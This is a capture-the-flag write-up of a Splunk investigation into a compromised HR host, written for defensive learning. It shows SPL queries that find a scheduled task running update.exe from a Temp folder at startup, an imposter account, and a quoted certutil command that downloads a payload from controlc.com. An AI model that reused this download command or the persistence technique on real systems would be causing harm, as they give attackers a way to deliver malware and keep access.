# Splunk Scenario: Investigating a Compromised HR Host

## Overview

An IDS flagged suspicious process execution on a host in the HR department. Only Windows process creation logs (Event ID 4688) were available, ingested into Splunk under the index `win_eventlogs`. My job was to work out what the attacker did, using the department list (HR: Haroon, Chris, Diana) to narrow things down.

## What I did

### 1. Checking the usernames first

Before searching for anything, I listed every username in the logs with a `stats count by UserName`. This showed that the names in the logs don't always match the names in the scenario. For example, "Chris" appears as `Chris.fort`. It also showed an account called `Amel1a` with only one event, sitting next to the real `Amelia` with 1071.

```spl
index=win_eventlogs
| stats count by UserName
```


<img width="1848" height="690" alt="Screenshot from 2026-12-15 08-00-59" src="https://github.com/user-attachments/assets/9a267246-f332-474b-9e04-39443eff5fdb" />


### 2. Finding the scheduled task

Windows scheduled tasks are created with `schtasks`, so I searched for that term and limited the results to the HR users.

```spl
index=win_eventlogs schtasks* UserName IN (Chris.fort, Haroon, Diana)
| table UserName CommandLine
```

Only one event came back. `Chris.fort` created a task called `OfficUpdater` that runs `update.exe` from his Temp folder every time the machine starts. A task that launches a program from a Temp folder is a common way for attackers to keep access.

<img width="1845" height="347" alt="Screenshot from 2026-12-15 08-12-22" src="https://github.com/user-attachments/assets/f91fa8ef-f650-4aff-a8bc-16af0fd1d200" />



### 3. Finding the payload download

Next I looked for a LOLBIN (a legitimate Windows tool abused by attackers) downloading something. A download needs a source, so I searched the command lines for `http`.

```spl
index=win_eventlogs *exe UserName IN (Chris.fort, Diana, Haroon) CommandLine=*http*
| stats count by UserName CommandLine
```

This returned a single event from `haroon`:

`certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe`
<img width="1845" height="347" alt="Screenshot from 2026-12-15 08-21-00" src="https://github.com/user-attachments/assets/36c4755f-559e-4749-a7a1-4cb8193fb9c1" />



I then opened the full event to read the rest of the details (host `HR_01`, executed on 2022-03-04).

<img width="1845" height="869" alt="Screenshot from 2026-12-15 08-44-28" src="https://github.com/user-attachments/assets/758f19b3-fc0e-42bd-b53f-eaf5855acc24" />

### 4. Counting the logs

I set the time picker to March 2022 and counted all events.

```spl
index=win_eventlogs
| stats count
```
<img width="1845" height="347" alt="Screenshot from 2026-12-15 08-35-13" src="https://github.com/user-attachments/assets/b0174939-7e3b-4653-9641-953acc486252" />


## Answers

| Question | Answer |
|---|---|
| HR user running scheduled tasks | `Chris.fort` |
| HR user who used a LOLBIN to download a payload | `haroon` |
| LOLBIN used | `certutil.exe` |
| Date executed | `2022-03-04` |
| Third-party site contacted | `controlc.com` |
| File saved on the host | `benign.exe` |
| Full URL | `https://controlc.com/e4d11035` |
| Flag in the payload | `THM{...}` |
| Logs ingested in March 2022 | `13959` |
| Imposter account | `Amel1a` |

## What I learned

- Check the real field values before filtering. My first queries failed because the logs said `Chris.fort`, not `Chris`.
- `UserName=Chris OR Haroon` only applies the field to the first name, so I used `UserName IN (...)` instead.
- The time picker decides what Splunk searches, so it has to match the period in the question.
- An account with a tiny event count next to a near-identical real one is worth investigating.
